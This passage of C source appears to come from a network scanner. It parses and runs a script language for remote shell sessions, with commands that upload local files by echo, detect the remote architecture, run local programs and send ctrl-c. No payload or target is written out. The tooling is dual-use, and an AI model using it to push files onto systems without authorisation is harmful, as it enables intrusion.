		cmd_puts_to_buf(conn_data, "\x03", sizeof("\x03") - 1); /* send ctrl+c */
		int ret = cmd_wrbuf_flush(conn_data, _DstBuf, _MaxCharCount);
		conn_data->rdbuf_sz = 0;
		conn_data->rdbuf[0] = '\0';
		set_next_cmd(conn_data);
		return ret;
	} break;
	}
lbl_exit_eintr:
	errno = EINTR;
	return -1;
}



static int cmd_close_handler(scanner_connection* conn) {
	cmd_handler_data_t* conn_data = (cmd_handler_data_t*)conn->user_data_for_handlers;

	if (conn_data->cmd_index != -1 && conn_data->cur_cmd != NULL) {
			switch (conn_data->cur_cmd->type) {
				case CMD_SEND_FILE:
					if (conn_data->sndfile.fd != INVALID_FD)
						fd_close(conn_data->sndfile.fd);
				break;
				case CMD_PROGRAMM:
					if (conn_data->io_programm.id != -1)
						process_kill(conn_data->io_programm.id);
					if (conn_data->io_programm.std_out != INVALID_FD)
						fd_close(conn_data->io_programm.std_out);
					if (conn_data->io_programm.std_in != INVALID_FD)
						fd_close(conn_data->io_programm.std_in);
				break;
			}
	}

	if (conn_data != NULL)
		fastalloc_free(sizeof(*conn_data), conn_data);
	return 0;
}

static int cmd_skip_if_statements(cmd_handler_data_t* conn_data, int index, int is_start) {
	for (int i = index; i < count_cmds; i++) {
		if (cmds[i]->type == CMD_IF) {
			int res = cmd_skip_if_statements(conn_data, i + 1, 0);
			if (res == -1)
				return -1;
			i = res;
			continue;
		} else if (cmds[i]->type == CMD_ELSE || cmds[i]->type == CMD_ELSEIF) {
			if (is_start == 1)
				return i;
			continue;
		} else if (cmds[i]->type == CMD_END_IF) {
			return i;
		} 
	}
	return -1;
}

//Handlers

cmd_handlers_t cmd_handlers = {
	cmd_open_handler,
	cmd_write_handler,
	cmd_read_handler,
	cmd_close_handler
};

int read_file_path_from_string(char* in_string, int len, char** begin, char**end) {
	char* c = in_string;
	char* b;
	char* m = c + ((len >= 0)? len: strlen(in_string));
	for (; c < m; c++) {
		if (*c == ' ' || *c == '\t')
			continue;
		if (*c == '\"') {
			c++;
			b = c;
			for (; ; c++) {
				if (c >= m)
					return 0;
				if (*c == '\"') {
					if (c == b)
						return 0;
					*begin = b;
					*end = c;
					return 1;
				}
			}
		} else {
			b = c;
			for (;c < m && *c != '\"' && *c != '\n' && *c != '\r' && *c != ' ' && *c != '\t' ; c++);
			if (b == c)
				return 0;
			*begin = b;
			*end = c;
			return 1;
		}
	}
	return 0;
}

int cmd_read_command_file(char* path_to_cmd_file, char* cmd_string) {
	int res = 0;
	char* buf = NULL;
	char* c = NULL, *m, *s, t;
	file_descriptor_t in_file;
	long file_size;

	if (path_to_cmd_file != NULL) {
		in_file = file_open(path_to_cmd_file, O_RDONLY, 0666);
		if (in_file == INVALID_FD)
			goto lbl_out;
		file_seek(in_file, 0, SEEK_END);
		file_size = file_tell(in_file);
		file_seek(in_file, 0, SEEK_SET);

		if (file_size == 0)
			goto lbl_out;

		buf = malloc(file_size + 20);
		if (buf == NULL)
			goto lbl_out;
		memset(buf + file_size, 0, 20);

		if (file_read(in_file, buf, file_size) < file_size)
			goto lbl_out;
		fd_close(in_file);
	} else if (cmd_string != NULL) {
		file_size = strlen(cmd_string);
		buf = malloc(file_size + 20);
		if (buf == NULL)
			goto lbl_out;
		memset(buf + file_size, 0, 20);
		memcpy(buf, cmd_string, file_size + 1);
		path_to_cmd_file = "<command_line>";
	} else {
		goto lbl_out;
	}
	in_file = INVALID_FD;

	c = buf;
	m = c + file_size;

	for (; c < m;) {
		for (; (c < m) && (*c == ' ' || *c == '\t'); c++);
		s = c;
		cmd_type type = CMD_COMMAND;
		if (*c == '#') {
			c++;
			if (c >= m)
				break;

			if (strncmp(c, "run", sizeof("run") - 1) == 0) { //used programm for send or recive commands
				//syntax: #run <local programm for run> <arg 0>...<arg n>
				type = CMD_PROGRAMM;
				s = c + (sizeof("run") - 1);
			} else if (strncmp(c, "send", sizeof("send") - 1) == 0) { //used for send file to remote machine via echo
				//syntax: #send <local source file> <remote dest file>
				type = CMD_SEND_FILE;
				s = c + (sizeof("send") - 1);
			} else if (strncmp(c, "arch", sizeof("arch") - 1) == 0) { //used for get remote computer architecture
				//syntax: #arch <remote env var name> [<path to binary from get arch>]
				type = CMD_GET_ARCH; //uname -m 
									 //type uname #if program not exist
									 // if [ -x /bin/uname ]
				s = c + (sizeof("arch") - 1);//https://unix.stackexchange.com/questions/12453/how-to-determine-linux-kernel-architecture
			} else if (strncmp(c, "if", sizeof("if") - 1) == 0) {
				//syntax: #if [cmp expression]
				type = CMD_IF;
				s = c + (sizeof("if") - 1);
			} else if (strncmp(c, "elseif", sizeof("elseif") - 1) == 0) {
				//syntax: #elseif [cmp expression]
				type = CMD_ELSEIF;
				s = c + (sizeof("elseif") - 1);
			} else if (strncmp(c, "else", sizeof("else") - 1) == 0) {
				//syntax: #else
				type = CMD_ELSE;
				s = c + (sizeof("else") - 1);
			} else if (strncmp(c, "endif", sizeof("endif") - 1) == 0) {
				//syntax: #endif
				type = CMD_END_IF;
				s = c + (sizeof("endif") - 1);
			} else if (strncmp(c, "write", sizeof("write") - 1) == 0) {
				//syntax: #write <string for write to remote side>
				type = CMD_WRITE;
				s = c + (sizeof("write") - 1);
			} else if (strncmp(c, "exit", sizeof("exit") - 1) == 0) {
				//syntax: #exit <strings for print> 
				type = CMD_EXIT;
				s = c + (sizeof("exit") - 1);
			} else if (strncmp(c, "set", sizeof("set") - 1) == 0) {
				//syntax: #set <dest var> <source value> 
				type = CMD_SET;
				s = c + (sizeof("set") - 1);
			} else if (strncmp(c, "lrecv", sizeof("lrecv") - 1) == 0) {
				//syntax: #lrecv <time sec for last recv time> 
				type = CMD_LRECV;
				s = c + (sizeof("lrecv") - 1);
			} else if (strncmp(c, "mltses", sizeof("mltses") - 1) == 0) {
				//syntax: #mltses <time sec for max session live time> 
				type = CMD_MLTSES;
				s = c + (sizeof("mltses") - 1);
			} else if (strncmp(c, "label", sizeof("label") - 1) == 0) {
				//syntax: #label <label for goto>
				type = CMD_LABEL;
				s = c + (sizeof("label") - 1);
			} else if (strncmp(c, "goto", sizeof("goto") - 1) == 0) {
				//syntax: #goto <label for goto>
				type = CMD_GOTO;
				s = c + (sizeof("goto") - 1);
			} else if (strncmp(c, "synch", sizeof("synch") - 1) == 0) {
				//syntax: #synch
				type = CMD_SYNCH;
				s = c + (sizeof("synch") - 1);
			} else if (strncmp(c, "wait", sizeof("wait") - 1) == 0) {
				//syntax: #wait <time waiting millisec>
				type = CMD_WAIT;
				s = c + (sizeof("wait") - 1);
			} else if (strncmp(c, "ctrlc", sizeof("ctrlc") - 1) == 0) {
				//syntax: #ctrlc
				type = CMD_CTRL_C;
				s = c + (sizeof("ctrlc") - 1);
			} else {
				c--;
			}
		}
		for (; (c < m) && (*c != '\n' && *c != '\r'); c++);
		t = *c;
		*c = '\0';

		cmds = realloc(cmds, (count_cmds + 3) * sizeof(cmds[0]));
		cmds[count_cmds] = fastalloc_calloc(sizeof(cmd_file_or_programm_t));

		switch (cmds[count_cmds]->type = type) {
		case CMD_SEND_FILE: {
			char *lb, *le, *rb, *re;
			if (!read_file_path_from_string(s, -1, &lb, &le) || (*le == '\0')) {
				printf("error parse #send in file %s\n", path_to_cmd_file);
				goto lbl_out;
			}
			*le = '\0';
			if (!read_file_path_from_string(le + 1, -1, &rb, &re)) {
				printf("error parse #send in file %s\n", path_to_cmd_file);
				goto lbl_out;
			}
			*re = '\0';
			cmds[count_cmds]->send_file.local_src_file = fastalloc_strdup16(lb);
			cmds[count_cmds]->send_file.remote_dst_file = fastalloc_strdup16(rb);
		} break;
		case CMD_PROGRAMM: {
			char *lb, *le, *argsb, *argse;
			if (!read_file_path_from_string(s, -1, &lb, &le)) {
				printf("error parse #run in file %s\n", path_to_cmd_file);
				goto lbl_out;
			}
			if (*le == '\0') {
				printf("error parse #run in file %s\n", path_to_cmd_file);
				goto lbl_out;
			}
			*le = '\0';
			argsb = le + 1;
			for (; (argsb < m) && (*argsb == ' ' || *argsb == '\t'); argsb++);
			argse = argsb;
			for (; (argse < m) && *argse != '\n' && *argse != '\r' && *argse != '\0'; argse++);
			if (argse > argsb) {
				*argse = '\0';
				cmds[count_cmds]->run_local_programm.args = fastalloc_strdup16(argsb);
			} else {
				cmds[count_cmds]->run_local_programm.args = fastalloc_strdup16("");
			}
			cmds[count_cmds]->run_local_programm.path = fastalloc_strdup16(lb);
		} break;
		case CMD_GET_ARCH: {
			char* bvar, *evar, *rb, *re;
			bvar = s;
			for (; (bvar < m) && (*bvar == ' ' || *bvar == '\t'); bvar++);
			if (*bvar == '\0') {
				printf("error parse #arch in file: %s\n", path_to_cmd_file);
				goto lbl_out;
			}
			evar = bvar;
			for (; (evar < m) && (*evar != ' ' && *evar != '\t' && *evar != '\0' && *evar != '\n' && *evar != '\r'); evar++);
			if (evar == bvar) {
				printf("error parse #arch in file: %s\n", path_to_cmd_file);
				goto lbl_out;
			}
			if (read_file_path_from_string(evar, -1, &rb, &re)) {
				*re = '\0';
			} else {
				rb = "/bin/echo"; /* by default */
			}
			*evar = '\0';
			cmds[count_cmds]->arch.var_name = fastalloc_strdup16(bvar);
			cmds[count_cmds]->arch.remote_binary = fastalloc_strdup16(rb);
		} break;
		case CMD_IF:
		case CMD_ELSEIF: {
			char* bvar, *evar;
			bvar = s;
			for (; (bvar < m) && (*bvar == ' ' || *bvar == '\t'); bvar++);
			if (*bvar == '\0') {
				if (type == CMD_IF) {
					printf("error parse #if in file: %s\n", path_to_cmd_file);
				} else {
					printf("error parse #elseif in file: %s\n", path_to_cmd_file);
				}
				goto lbl_out;
			}
			evar = bvar;
			for (; (evar < m) && (*evar != '\0' && *evar != '\n' && *evar != '\r'); evar++);
			if (evar == bvar) {
				if (type == CMD_IF) {
					printf("error parse #if in file: %s\n", path_to_cmd_file);
				} else {
					printf("error parse #elseif in file: %s\n", path_to_cmd_file);
				}
				goto lbl_out;
			}
			*evar = '\0';
			cmds[count_cmds]->if_cond.cond = fastalloc_strdup16(bvar);
		} break;
		case CMD_ELSE:
		case CMD_END_IF:
			break;
		case CMD_WRITE: {
			char* bvar, *evar;
			bvar = s;
			for (; (bvar < m) && (*bvar == ' ' || *bvar == '\t'); bvar++);
			if (*bvar == '\0') {
				printf("error parse #write in file: %s\n", path_to_cmd_file);
				goto lbl_out;
			}
			evar = bvar;
			for (; (evar < m) && (*evar != '\0' && *evar != '\n' && *evar != '\r'); evar++);
			if (evar == bvar) {
				printf("error parse #write in file: %s\n", path_to_cmd_file);
				goto lbl_out;
			}
			*evar = '\0';
			cmds[count_cmds]->write.len = strlen(bvar) + 1;
			cmds[count_cmds]->write.val = malloc(cmds[count_cmds]->write.len + 1);
			strcpy(cmds[count_cmds]->write.val, bvar);
			strcat(cmds[count_cmds]->write.val, "\n");
		} break;
		case CMD_EXIT: {
			char* bvar, *evar;
			bvar = s;
			for (; (bvar < m) && (*bvar == ' ' || *bvar == '\t'); bvar++);
			evar = bvar;
			for (; (evar < m) && (*evar != '\0' && *evar != '\n' && *evar != '\r'); evar++);
			*evar = '\0';
			cmds[count_cmds]->exit.len = strlen(bvar) + 1;
			cmds[count_cmds]->exit.print_str = malloc(cmds[count_cmds]->exit.len + 1);
			strcpy(cmds[count_cmds]->exit.print_str, bvar);
			strcat(cmds[count_cmds]->exit.print_str, "\n");
		} break;
		case CMD_SET: {
			char *lb, *le, *rb, *re;
			if (!read_file_path_from_string(s, -1, &lb, &le) || (*le == '\0')) {
				printf("error parse #set in file: %s\n", path_to_cmd_file);
				goto lbl_out;
			}
			*le = '\0';
			if (!read_file_path_from_string(le + 1, -1, &rb, &re)) {
				printf("error parse #set in file: %s\n", path_to_cmd_file);
				goto lbl_out;
			}
			*re = '\0';
			cmds[count_cmds]->set.dst = fastalloc_strdup16(lb);
			cmds[count_cmds]->set.src = fastalloc_strdup16(rb);
		} break;
		case CMD_LRECV: {
			char* bvar, *evar;
			for (bvar = s; (bvar < m) && (*bvar == ' ' || *bvar == '\t'); bvar++);
			for (evar = bvar; (evar < m) && (*evar != '\0' && *evar >= '0' && *evar <= '9'); evar++);
			*evar = '\0';
			cmds[count_cmds]->lrecv.wait_sec = atoi(bvar);
			if ((cmds[count_cmds]->lrecv.wait_sec <= 0) || (cmds[count_cmds]->lrecv.wait_sec > (60 * 60))) {
				printf("error parse #lrecv in file: %s\n", path_to_cmd_file);
				goto lbl_out;
			}
		} break;
		case CMD_MLTSES: {
			char* bvar, *evar;
			for (bvar = s; (bvar < m) && (*bvar == ' ' || *bvar == '\t'); bvar++);
			for (evar = bvar; (evar < m) && (*evar != '\0' && *evar >= '0' && *evar <= '9'); evar++);
			*evar = '\0';
			cmds[count_cmds]->mltses.wait_sec = atoi(bvar);
			if ((cmds[count_cmds]->mltses.wait_sec <= 0) || (cmds[count_cmds]->mltses.wait_sec > (60 * 60 * 2))) {
				printf("error parse #mltses in file: %s\n", path_to_cmd_file);
				goto lbl_out;
			}
		} break;
		case CMD_LABEL: {
			char* bvar, *evar;
			for (bvar = s; (bvar < m) && (*bvar == ' ' || *bvar == '\t'); bvar++);
			if (*bvar == '\0') {
				printf("error parse #label in file: %s\n", path_to_cmd_file);
				goto lbl_out;
			}
			for (evar = bvar; (evar < m) && (*evar != '\0' && *evar != ' ' && *evar != '\t' && *evar != '\n' && *evar != '\r'); evar++);
			if (evar == bvar) {
				printf("error parse #label in file: %s\n", path_to_cmd_file);
				goto lbl_out;
			}
			*evar = '\0';
			cmds[count_cmds]->label.val = fastalloc_strdup16(bvar);
		} break;
		case CMD_GOTO: {
			char* bvar, *evar;
			for (bvar = s; (bvar < m) && (*bvar == ' ' || *bvar == '\t'); bvar++);
			if (*bvar == '\0') {
				printf("error parse #goto in file: %s\n", path_to_cmd_file);
				goto lbl_out;
			}
			for (evar = bvar; (evar < m) && (*evar != '\0' && *evar != ' ' && *evar != '\t' && *evar != '\n' && *evar != '\r'); evar++);
			if (evar == bvar) {
				printf("error parse #goto in file: %s\n", path_to_cmd_file);
				goto lbl_out;
			}
			*evar = '\0';
			cmds[count_cmds]->goto_label.val = fastalloc_strdup16(bvar);
		} break;
		case CMD_SYNCH:
			break;
		case CMD_CTRL_C:
			break;
		case CMD_WAIT: {
			char* bvar, *evar;
			for (bvar = s; (bvar < m) && (*bvar == ' ' || *bvar == '\t'); bvar++);
			for (evar = bvar; (evar < m) && (*evar != '\0' && *evar >= '0' && *evar <= '9'); evar++);
			*evar = '\0';
			cmds[count_cmds]->wait.wait_millisec = atoi(bvar);
			if ((cmds[count_cmds]->wait.wait_millisec <= 0) || (cmds[count_cmds]->wait.wait_millisec >(60 * 60 * 2 * 1000))) {
				printf("error parse #wait in file: %s\n", path_to_cmd_file);
				goto lbl_out;
			}
		} break;
		default: { //CMD_COMMAND
			int len;
			if (*((uint16_t*)s) == *((uint16_t*)"##")) { /* skip comment. not send to remote side */
				fastalloc_free(sizeof(*(cmds[count_cmds])), cmds[count_cmds]);
				goto lbl_to_next_cmd;
			} else {
				for (s--; s >= buf && (*s == ' ' || *s == '\t'); s--);
				s++;
				for (len = 0; s[len] != '\0'; len++);

				cmds[count_cmds]->command.val = malloc(len + 3);
				cmds[count_cmds]->command.len = len;
				memcpy(cmds[count_cmds]->command.val, s, len + 1);
				strcat(cmds[count_cmds]->command.val, "\n");
				cmds[count_cmds]->command.len++;
			}
		  }
		}
		count_cmds++;
	lbl_to_next_cmd:;
		*c = t;
		if ((c < m) && (*c == '\r')) c++;
		if ((c < m) && (*c == '\n')) c++;
	}
	res = 1;
lbl_out:
	if (in_file != INVALID_FD)
		fd_close(in_file);
	if (buf != NULL)
		free(buf);
	return res;
}

static int cmd_consume_any_prompt(char *in_buf, int end_buf) {
	int prompt_ending = -1;
	char* s = in_buf;
	for (int i = end_buf - 1; i >= 0; i--) {
		char c = s[i];
		if (/*c == ':' ||*/ c == '>' || c == '$' || c == '#' || c == '%') {
			prompt_ending = i + 1;
			break;
		} else if (c == ' ' || c == '\t' || c == '\0') {
			continue;
		}
		break;
	}
	return prompt_ending;
}

